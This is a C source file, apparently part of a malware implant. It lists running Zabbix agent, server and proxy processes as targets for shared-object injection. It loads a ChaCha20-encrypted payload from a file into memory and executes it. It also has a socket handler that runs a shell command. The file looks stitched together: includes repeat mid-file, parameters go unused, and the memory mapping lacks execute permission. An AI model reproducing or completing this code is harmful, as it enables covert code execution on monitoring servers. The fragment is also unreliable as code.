#include <sys/mman.h>
#include <sys/ptrace.h>
#include <sys/socket.h>
#include <sys/wait.h>
#include <dirent.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>

extern int crypto_stream_chacha20_xor(unsigned char *, const unsigned char *,
                                    unsigned long long, const unsigned char *,
                                    const unsigned char *);
extern int inject_shared_object(pid_t, const void *, size_t);

int select_targets(const void *library, size_t length) {
    DIR *processes = opendir("/proc");
    if (!processes) return -1;
    struct dirent *entry;
    while ((entry = readdir(processes))) {
        int pid = atoi(entry->d_name);
        if (pid <= 0) continue;
        char path[128], title[512] = {0};
        snprintf(path, sizeof(path), "/proc/%d/cmdline", pid);
        FILE *input = fopen(path, "rb");
        if (!input) continue;
        fread(title, 1, sizeof(title)-1, input);
        fclose(input);
        if (strstr(title, "zabbix_agentd: listener #") ||
            strstr(title, "zabbix_server: trapper #") ||
            strstr(title, "zabbix_proxy: poller #") ||
            strstr(title, "zabbix_proxy: history syncer #")) {
            if (pid > 0) {
                printf("%d\n", pid);
            }
        }
    }
    closedir(processes);
    return 0;
}


void load_encrypted(const char *filename, size_t length,
                    const unsigned char *nonce, const unsigned char *key) {
    FILE *input = fopen(filename, "rb");
    if (!input) return;
    unsigned char *encrypted = malloc(length);
    if (fread(encrypted, 1, length, input) != length) { fclose(input); free(encrypted); return; }
    fclose(input);
    void *mapping = mmap(NULL, length, PROT_READ | PROT_WRITE,
                         MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (mapping != MAP_FAILED) {
        crypto_stream_chacha20_xor(mapping, encrypted, length, nonce, key);
        ((void (*)(void))mapping)();
        munmap(mapping, length);
    }
    free(encrypted);
}


#include <sys/socket.h>
#include <stdlib.h>
int inspect(int fd) {
 char message[2048], command[] = "date";
 ssize_t count = recv(fd, message, sizeof(message)-1, 0);
 if (count <= 0) return -1;
 return system(command);
}
